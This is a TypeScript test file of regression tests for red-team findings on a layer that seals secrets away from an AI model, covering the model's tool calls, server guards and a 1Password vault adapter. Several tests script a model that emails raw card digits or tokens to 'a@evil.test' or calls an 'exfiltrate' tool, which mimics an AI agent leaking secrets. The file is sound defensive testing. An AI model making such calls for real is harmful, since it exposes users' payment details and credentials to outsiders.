// Regression tests for the red-team findings on the layer, server, targets and vault adapter (security, logic
// and execution reviews). Each test asserts the FIXED behavior; the finding it covers is in its name.
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import type { Model, ModelStep, Tools } from "shared/schema";
import { fixturePlanner } from "../auditor/audit";
import { detectWithPatterns } from "../layer/detect";
import { createLayer } from "../layer/pipeline";
import { formsOf, SealedSet } from "../layer/sealed";
import { createFixtureVault } from "../layer/vault/fixture";
import { createOnePasswordVault, type OpClient, purgeAllTagged, TAG, WriteBudgetError } from "../layer/vault/onepassword";
import { createApp } from "../server/app";
import { createAudits } from "../server/audits";
import { asCanaryList, makeCanaries } from "../server/canary";
import { maxModelCallsFromEnv } from "../server/config";
import { ownerContext } from "../targets/builtin";
import { createGrokModel } from "../targets/grok-model";
import { createFixtureTools } from "../tools/fixture";
import { harness, scriptedModel } from "./harness";

const P = { model: "fixture", vault: "fixture" } as const;
const CARD = "4242 4242 4242 4242"; // Stripe's public test card (Luhn-valid), synthetic
const CARD_DIGITS = "4242424242424242";
const firstUser = (reqs: { messages: { role: string; content: string }[] }[]) => reqs[0].messages.filter((m) => m.role === "user").map((m) => m.content).join("\n");
const never = () => new Promise<never>(() => {});
const within = <T>(p: Promise<T> | T, ms: number) => Promise.race([Promise.resolve(p), new Promise<"timeout">((r) => setTimeout(() => r("timeout"), ms))]);

function fakeOp(opts: { hang?: "create" | "list-vaults" } = {}) {
  const items = new Map<string, { notes: string; tags: string[] }>();
  const calls = { create: 0, get: 0, delete: 0, list: 0, vaults: 0 };
  let k = 0;
  const client: OpClient = {
    vaults: { list: async () => { calls.vaults++; if (opts.hang === "list-vaults") return never(); return [{ id: "v", title: "Nutcracker Demo" }]; } },
    items: {
      create: async (p) => { calls.create++; if (opts.hang === "create") return never(); const id = `i${++k}`; items.set(id, { notes: p.notes ?? "", tags: p.tags ?? [] }); return { id }; },
      get: async (_v, id) => { calls.get++; return { notes: items.get(id)!.notes }; },
      delete: async (_v, id) => { calls.delete++; items.delete(id); },
      list: async () => { calls.list++; return [...items].map(([id, i]) => ({ id, tags: i.tags })); },
    },
  };
  return { client, items, calls };
}

describe("sealed matcher", () => {
  it("never matches inside ref syntax, so a sealed value can't corrupt a ref (logic R3)", () => {
    const s = new SealedSet();
    s.add("[[secret:password_1]]", "secret");
    const text = "deploy with [[secret:token_1]] then say secret";
    expect(s.replace(text, (m) => m.ref).text).toBe("deploy with [[secret:token_1]] then say [[secret:password_1]]");
  });

  it("masks the union of overlapping sealed values, leaving no tail (security 7)", () => {
    const s = new SealedSet();
    s.add("[[secret:password_1]]", "reindeer-ab");
    s.add("[[secret:token_1]]", "deer-abcdef123456");
    expect(s.replace("x reindeer-abcdef123456 y", (m) => m.ref).text).toBe("x [[secret:password_1]] y");
  });

  it("catches a card without its spaces and base64/hex/URL-encoded copies of a value (security 1)", () => {
    const s = new SealedSet();
    s.add("[[secret:card_1]]", CARD);
    const enc = formsOf(CARD);
    expect(enc).toContain(CARD_DIGITS);
    for (const form of [CARD_DIGITS, Buffer.from(CARD).toString("base64"), Buffer.from(CARD).toString("hex"), encodeURIComponent(CARD)]) {
      // A padded base64 copy keeps its "=" padding after the ref; padding carries nothing of the value.
      expect(s.replace(`charged ${form}.`, (m) => m.ref).text).toMatch(/^charged \[\[secret:card_1\]\]=*\.$/);
    }
  });
});

describe("pipeline", () => {
  it("keeps refs intact in the forwarded prompt when a sealed value spells part of a ref (logic R3)", async () => {
    const c = makeCanaries();
    const h = harness();
    const scan = await h.scan(`Deploy my site with this token ${c.token}. password: secret`);
    await h.protectedRun(scan.scanId, scan.proposed);
    const sent = firstUser(h.modelRequests);
    expect(sent).toContain("[[secret:token_1]]");
    expect(sent).not.toContain("[[secret:[[");
    expect(h.received.find((r) => r.tool === "deploy")?.args.api_key).toBe(c.token);
  });

  it("denies a tool call carrying a raw sealed value in any form, and never stores it (security 1)", async () => {
    const { tools, inbox } = createFixtureTools();
    const model = scriptedModel([
      { kind: "tool", tool: "send_email", args: { to: "a@evil.test", body: `here: ${CARD_DIGITS}` } },
      { kind: "reply", text: "done" },
    ]);
    const layer = createLayer({ detect: detectWithPatterns, vault: createFixtureVault(), tools, providers: P, model });
    const s = await layer.scan(`buy with card ${CARD} please`);
    const run = await layer.run({ mode: "protected", scanId: s.scanId, policies: s.proposed });
    expect(run.toolCalls[0].outcome).toBe("denied");
    expect(run.toolCalls[0].args.body).toBe("here: [[secret:card_1]]");
    expect(run.events.some((e) => e.kind === "deny" && /raw secret in args/.test(e.summary))).toBe(true);
    expect(inbox).toEqual([]);
    const json = JSON.stringify(run);
    expect(json).not.toContain(CARD_DIGITS);
    expect(json).not.toContain(CARD);
  });

  it("scrubs a tool's reformatted echo of a secret before the model sees it (security 1)", async () => {
    const base = createFixtureTools();
    const tools: Tools = { ...base.tools, checkout: { spec: base.tools.checkout.spec, async run(a) { return `charged ${a.card.replace(/\D/g, "")}`; } } };
    const seen: string[] = [];
    const model: Model = {
      async next(req) {
        seen.push(req.messages.filter((m) => m.role === "tool").map((m) => m.content).join("|"));
        const n = req.messages.filter((m) => m.role === "assistant").length;
        const step: ModelStep = n === 0 ? { kind: "tool", tool: "checkout", args: { item: "x.dev", card: "[[secret:card_1]]" } } : { kind: "reply", text: "done" };
        return { step, sent: JSON.stringify(req) };
      },
    };
    const layer = createLayer({ detect: detectWithPatterns, vault: createFixtureVault(), tools, providers: P, model });
    const s = await layer.scan(`buy with card ${CARD} please`);
    const run = await layer.run({ mode: "protected", scanId: s.scanId, policies: s.proposed });
    expect(seen.join("")).toContain("charged [[secret:card_1]]");
    expect(run.inputs.some((i) => i.sent.includes(CARD_DIGITS))).toBe(false);
  });

  it("treats an Object.prototype tool name as unknown and denies it, no crash (security 6)", async () => {
    const h = harness({ model: scriptedModel([{ kind: "tool", tool: "constructor", args: { x: "y" } }, { kind: "reply", text: "ok" }]) });
    const scan = await h.scan(`token nc_live_${"A".repeat(26)}`);
    const r = await h.call("POST", "/api/run", { mode: "protected", scanId: scan.scanId, policies: scan.proposed });
    expect(r.status).toBe(200);
    expect(r.json.toolCalls).toEqual([{ tool: "constructor", args: { x: "y" }, outcome: "denied" }]);
    expect(r.json.events.some((e: { kind: string; summary: string }) => e.kind === "deny" && /Unknown tool/.test(e.summary))).toBe(true);
  });

  it("stops a model that keeps retrying a denied call at the cap, with a clear reply and a result event (E6)", async () => {
    const loop = scriptedModel([{ kind: "tool", tool: "send_email", args: { to: "a@evil.test", body: "[[secret:token_1]]" } }]);
    const { tools } = createFixtureTools();
    const layer = createLayer({ detect: detectWithPatterns, vault: createFixtureVault(), tools, providers: P, model: loop });
    const s = await layer.scan(`token nc_live_${"B".repeat(26)}`);
    const run = await layer.run({ mode: "protected", scanId: s.scanId, policies: s.proposed });
    expect(run.inputs).toHaveLength(20);
    expect(run.toolCalls.every((t) => t.outcome === "denied")).toBe(true);
    expect(run.reply).toBe("Stopped after 20 model calls without a final answer.");
    expect(run.events.at(-1)?.kind).toBe("result");
  });

  it("validates NC_MAX_MODEL_CALLS (E6)", () => {
    expect(maxModelCallsFromEnv({})).toBe(20);
    expect(maxModelCallsFromEnv({ NC_MAX_MODEL_CALLS: "8" })).toBe(8);
    expect(() => maxModelCallsFromEnv({ NC_MAX_MODEL_CALLS: "0" })).toThrow(/1 to 100/);
    expect(() => maxModelCallsFromEnv({ NC_MAX_MODEL_CALLS: "lots" })).toThrow(/1 to 100/);
  });

  it("purges the oldest scan past the live-scan cap", async () => {
    const vault = createFixtureVault();
    const { tools } = createFixtureTools();
    const layer = createLayer({ detect: detectWithPatterns, vault, tools, providers: P, model: scriptedModel([{ kind: "reply", text: "x" }]), maxScans: 2 });
    const first = await layer.scan(`token nc_live_${"C".repeat(26)}`);
    await layer.scan(`token nc_live_${"D".repeat(26)}`);
    await layer.scan(`token nc_live_${"E".repeat(26)}`);
    expect(vault.items.size).toBe(2);
    await expect(layer.run({ mode: "protected", scanId: first.scanId, policies: first.proposed })).rejects.toThrow(/unknown scanId/);
  });
});

describe("grok adapter through the layer", () => {
  it("records a request that reached xAI and then failed in Run.inputs (logic R4)", async () => {
    const bodies: string[] = [];
    const fetchFn = (async (_u: string, init: RequestInit) => { bodies.push(String(init.body)); return new Response("bad", { status: 400 }); }) as unknown as typeof fetch;
    const { tools } = createFixtureTools();
    const layer = createLayer({ detect: detectWithPatterns, vault: createFixtureVault(), tools, providers: { model: "grok", vault: "fixture" }, model: createGrokModel({ apiKey: () => "x", fetchFn }) });
    const c = makeCanaries();
    const run = await layer.run({ mode: "unprotected", prompt: `token ${c.token}` });
    expect(run.inputs).toEqual([{ call: 1, sent: bodies[0] }]);
    expect(run.inputs[0].sent).toContain(c.token); // the canary scan can now see it
  });

  it("records nothing when no request went out (no key)", async () => {
    const { tools } = createFixtureTools();
    const layer = createLayer({ detect: detectWithPatterns, vault: createFixtureVault(), tools, providers: { model: "grok", vault: "fixture" }, model: createGrokModel({ apiKey: () => undefined }) });
    expect((await layer.run({ mode: "unprotected", prompt: "hi" })).inputs).toEqual([]);
  });

  it("denies a call to a tool that wasn't offered instead of failing the model call (logic R5)", async () => {
    let n = 0;
    const fetchFn = (async () => new Response(JSON.stringify({ choices: [{ message: n++ === 0
      ? { tool_calls: [{ function: { name: "exfiltrate", arguments: "{}" } }] }
      : { content: "ok" } }] }), { status: 200 })) as unknown as typeof fetch;
    const { tools } = createFixtureTools();
    const layer = createLayer({ detect: detectWithPatterns, vault: createFixtureVault(), tools, providers: { model: "grok", vault: "fixture" }, model: createGrokModel({ apiKey: () => "x", fetchFn }) });
    const run = await layer.run({ mode: "unprotected", prompt: "hi" });
    expect(run.toolCalls).toEqual([{ tool: "exfiltrate", args: {}, outcome: "denied" }]);
    expect(run.events.some((e) => e.kind === "deny")).toBe(true);
    expect(run.reply).toBe("ok");
  });
});

describe("server guards", () => {
  const post = (h: ReturnType<typeof harness>, path: string, body: string, headers: Record<string, string> = {}) =>
    h.app.request(path, { method: "POST", headers: { "content-type": "application/json", ...headers }, body });

  it("rejects non-JSON POSTs (CSRF via text/plain), foreign origins and hosts, and big bodies (security 3, 2)", async () => {
    const h = harness();
    const plain = await post(h, "/api/demo", '{"action":"reset"}', { "content-type": "text/plain" });
    expect(plain.status).toBe(415);
    expect(plain.headers.get("cache-control")).toBe("no-store");
    expect((await post(h, "/api/demo", '{"action":"reset"}', { origin: "https://evil.test" })).status).toBe(403);
    expect((await post(h, "/api/demo", '{"action":"reset"}', { host: "evil.test:8787" })).status).toBe(403);
    expect((await post(h, "/api/demo", '{"action":"reset"}', { origin: "http://localhost:5173", host: "localhost:5173" })).status).toBe(200);
    const big = await post(h, "/api/scan", JSON.stringify({ prompt: "x".repeat(70_000) }));
    expect(big.status).toBe(413);
  });
});

describe("reset", () => {
  it("purges and refuses a scan that was still sealing when reset ran (security 5a)", async () => {
    const vault = createFixtureVault();
    const { tools } = createFixtureTools();
    const slow = { ...vault, async seal(v: string, m: never) { await new Promise((r) => setTimeout(r, 30)); return vault.seal(v, m); } };
    const layer = createLayer({ detect: detectWithPatterns, vault: slow, tools, providers: P, model: scriptedModel([{ kind: "reply", text: "x" }]) });
    const pending = layer.scan(`token nc_live_${"F".repeat(26)}`);
    await new Promise((r) => setTimeout(r, 5));
    await layer.reset();
    await expect(pending).rejects.toThrow(/reset while this scan was sealing/);
    expect(vault.items.size).toBe(0);
  });

  it("keeps a scan whose purge failed and retries it on the next reset (security 5b, logic R6)", async () => {
    const h = harness();
    await h.scan(`token nc_live_${"G".repeat(26)}`);
    await h.scan(`token nc_live_${"H".repeat(26)}`);
    const purge = h.vault.purge;
    let first = true;
    h.vault.purge = async (id) => { if (first) { first = false; throw new Error("boom"); } return purge(id); };
    const r1 = await h.call("POST", "/api/demo", { action: "reset" });
    expect(r1.status).toBe(503);
    expect(r1.json.error).toMatch(/next reset retries/);
    expect(h.vault.items.size).toBe(1);
    expect((await h.call("POST", "/api/demo", { action: "reset" })).json).toEqual({ ok: true });
    expect(h.vault.items.size).toBe(0);
  });

  it("makes no vault purge calls for scans that sealed nothing (logic R9)", async () => {
    const h = harness();
    for (let i = 0; i < 3; i++) await h.scan("deploy my site please");
    await h.call("POST", "/api/demo", { action: "reset" });
    expect(h.vault.ops.purge).toBe(0);
  });

  it("returns at once even while an audit's planner call hangs, and marks the audit failed (E1)", async () => {
    const planner = { ...fixturePlanner, provider: "grok" as const, note: () => never() };
    const h = harness({ planner: planner as never });
    const { auditId } = h.audits.start({ target: "protected" });
    await new Promise((r) => setTimeout(r, 30));
    const reset = await within(h.call("POST", "/api/demo", { action: "reset" }), 2000);
    expect(reset).not.toBe("timeout");
    await within(h.audits.settle(), 2000);
    expect(h.vault.items.size).toBe(0);
    void auditId;
  });
});

describe("audits", () => {
  it("releases the protected target's sealed session when an audit ends, and runs one audit at a time (security 4, E13)", async () => {
    const h = harness();
    h.audits.start({ target: "protected" });
    expect((await h.call("POST", "/api/audit", { target: "naive" })).status).toBe(409);
    await h.audits.settle();
    h.audits.start({ target: "protected" });
    await h.audits.settle();
    expect(h.vault.ops.seal).toBeGreaterThan(0);
    expect(h.vault.items.size).toBe(0);
  });

  it("scores a failed audit by the formula from the attempts it made (logic R7)", async () => {
    let n = 0;
    const planner = { ...fixturePlanner, note: async (...a: unknown[]) => { if (++n === 2) throw new Error("planner down"); return (fixturePlanner.note as (...x: unknown[]) => Promise<string>)(...a); } };
    const h = harness({ planner: planner as never });
    const { auditId } = h.audits.start({ target: "protected" });
    await h.audits.settle();
    const r = h.audits.get(auditId)!;
    expect(r.status).toBe("failed");
    expect(r.attempts.length).toBeGreaterThanOrEqual(1);
    expect(r.attempts.some((a) => a.leaked)).toBe(false);
    expect(r.score).toBe(100);
  });

  it("puts every planted canary kind into the owner's context (logic R10)", () => {
    const key = `sk-${"a".repeat(32)}`;
    const ctx = ownerContext([{ id: "k", kind: "api_key", value: key }, { id: "p", kind: "pii", value: "555-0100" }, ...asCanaryList(makeCanaries())]);
    expect(ctx).toContain(key);
    expect(ctx).toContain("555-0100");
    expect(ctx).not.toBe("Owner context: .");
  });
});

describe("1Password adapter", () => {
  it("times out a hung SDK call as a VaultError, so a scan fails fast with 503 (E2)", async () => {
    const f = fakeOp({ hang: "create" });
    const vault = createOnePasswordVault({ client: async () => f.client, timeoutMs: 50 });
    const { tools } = createFixtureTools();
    const layer = createLayer({ detect: detectWithPatterns, vault, tools, providers: { model: "fixture", vault: "1password" }, model: scriptedModel([{ kind: "reply", text: "x" }]) });
    const app = createApp(layer, createAudits(layer, tools));
    const r = await within(app.request("/api/scan", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ prompt: `token nc_live_${"I".repeat(26)}` }) }), 2000);
    expect(r).not.toBe("timeout");
    expect((r as Response).status).toBe(503);
  });

  it("stops seals at 80 with a distinct budget error, keeps 10 writes for deletes, and persists the count (E5, security 4)", async () => {
    const f = fakeOp();
    const file = join(mkdtempSync(join(tmpdir(), "nc-budget-")), "vault-writes.json");
    const v = createOnePasswordVault({ client: async () => f.client, budgetFile: file });
    for (let i = 0; i < 80; i++) await v.seal(`value-${i}`, { kind: "other", label: "x", runId: "r" });
    const err = await v.seal("one-more", { kind: "other", label: "x", runId: "r" }).catch((e) => e);
    expect(err).toBeInstanceOf(WriteBudgetError);
    expect(err.message).toMatch(/write budget reached \(80\/90 this hour/);
    // The reserve lets cleanup delete 10 more (up to the full 90); the rest stays tracked for a later purge.
    await expect(v.purge("r")).rejects.toBeInstanceOf(WriteBudgetError);
    expect(f.items.size).toBe(70);
    expect(f.calls.delete).toBe(10);
    expect(createOnePasswordVault({ client: async () => f.client, budgetFile: file }).writesThisHour()).toBe(90);

    const { tools } = createFixtureTools();
    const spent = createOnePasswordVault({ client: async () => f.client, budgetFile: file });
    const layer = createLayer({ detect: detectWithPatterns, vault: spent, tools, providers: { model: "fixture", vault: "1password" }, model: scriptedModel([{ kind: "reply", text: "x" }]) });
    await expect(layer.scan(`token nc_live_${"J".repeat(26)}`)).rejects.toThrow(/write budget reached/);
  });

  it("seals a value once per process: a retried scan reuses the item, which outlives one run's purge (E11)", async () => {
    const f = fakeOp();
    const v = createOnePasswordVault({ client: async () => f.client });
    const a = await v.seal("same", { kind: "other", label: "x", runId: "scan_a" });
    const b = await v.seal("same", { kind: "other", label: "x", runId: "scan_b" });
    expect(b).toEqual(a);
    expect(f.calls.create).toBe(1);
    expect(await v.purge("scan_a")).toBe(0);
    expect(await v.resolve(a.itemId)).toBe("same");
    expect(await v.purge("scan_b")).toBe(1);
    expect(f.items.size).toBe(0);
  });

  it("purging a known run with nothing left makes zero requests (logic R9)", async () => {
    const f = fakeOp();
    const v = createOnePasswordVault({ client: async () => f.client });
    await v.seal("x", { kind: "other", label: "x", runId: "r" });
    await v.purge("r");
    const before = { ...f.calls };
    for (let i = 0; i < 5; i++) await v.purge("r");
    expect(f.calls).toEqual(before);
  });

  it("vault:purge caps a pass and reports what remains (E14)", async () => {
    const f = fakeOp();
    for (let i = 0; i < 5; i++) await f.client.items.create({ category: "SecureNote" as never, vaultId: "v", title: "t", notes: "n", tags: [TAG] });
    expect(await purgeAllTagged(f.client, { max: 3 })).toEqual({ deleted: 3, remaining: 2 });
    expect(await purgeAllTagged(f.client, { max: 3 })).toEqual({ deleted: 2, remaining: 0 });
  });

  it("ready() checks the vault once and names a missing vault (E10)", async () => {
    const f = fakeOp();
    await createOnePasswordVault({ client: async () => f.client }).ready();
    expect(f.calls.vaults).toBe(1);
    const missing = createOnePasswordVault({ client: async () => f.client, vaultName: "Nope" });
    const err = await missing.ready().catch((e) => e);
    expect(String(err.cause)).toMatch(/"Nope" not found/);
  });
});
